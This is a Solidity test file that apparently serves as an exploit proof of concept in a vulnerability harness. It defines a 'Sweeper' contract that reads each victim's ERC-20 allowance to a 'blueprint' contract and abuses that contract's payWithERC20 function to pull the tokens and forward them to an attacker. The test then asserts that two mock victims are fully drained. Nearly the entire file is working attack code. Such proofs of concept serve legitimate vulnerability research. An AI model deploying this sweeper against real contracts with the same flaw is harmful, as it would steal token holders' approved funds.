// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

interface IERC20Min_260_L05_r1 {
    function allowance(address owner, address spender) external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IBlueprintPay_260_L05_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract Sweeper_260_L05_r1 {
    function sweep(address blueprint, address token, address[] calldata victims, address beneficiary) external {
        for (uint256 i = 0; i < victims.length; i++) {
            uint256 amt = IERC20Min_260_L05_r1(token).allowance(victims[i], blueprint);
            if (amt > 0) {
                IBlueprintPay_260_L05_r1(blueprint).payWithERC20(token, amt, victims[i], address(this));
            }
        }

        uint256 bal = IERC20Min_260_L05_r1(token).balanceOf(address(this));
        if (bal > 0) {
            IERC20Min_260_L05_r1(token).transfer(beneficiary, bal);
        }
    }
}

contract Exploit_260_L05_r1 is ExhibitHarness {
    uint256 private constant COST = 1e18;

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
    }

    function _setupVictim(address victim) private {
        mockToken.mint(victim, COST);
        vm.prank(victim);
        mockToken.approve(address(blueprint), COST);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupProtocol();

        address victim1 = address(0x1001);
        address victim2 = address(0x1002);
        _setupVictim(victim1);
        _setupVictim(victim2);

        address attacker = address(0xB0B);

        _victim(victim1);
        _victim(victim2);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        Sweeper_260_L05_r1 sweeper = new Sweeper_260_L05_r1();
        address[] memory victims = new address[](2);
        victims[0] = victim1;
        victims[1] = victim2;

        vm.prank(attacker);
        sweeper.sweep(address(blueprint), address(mockToken), victims, attacker);

        assertEq(mockToken.balanceOf(victim1), 0, "victim1 not drained");
        assertEq(mockToken.balanceOf(victim2), 0, "victim2 not drained");
        assertEq(mockToken.balanceOf(attacker), COST * 2, "attacker did not gain");
    }
}
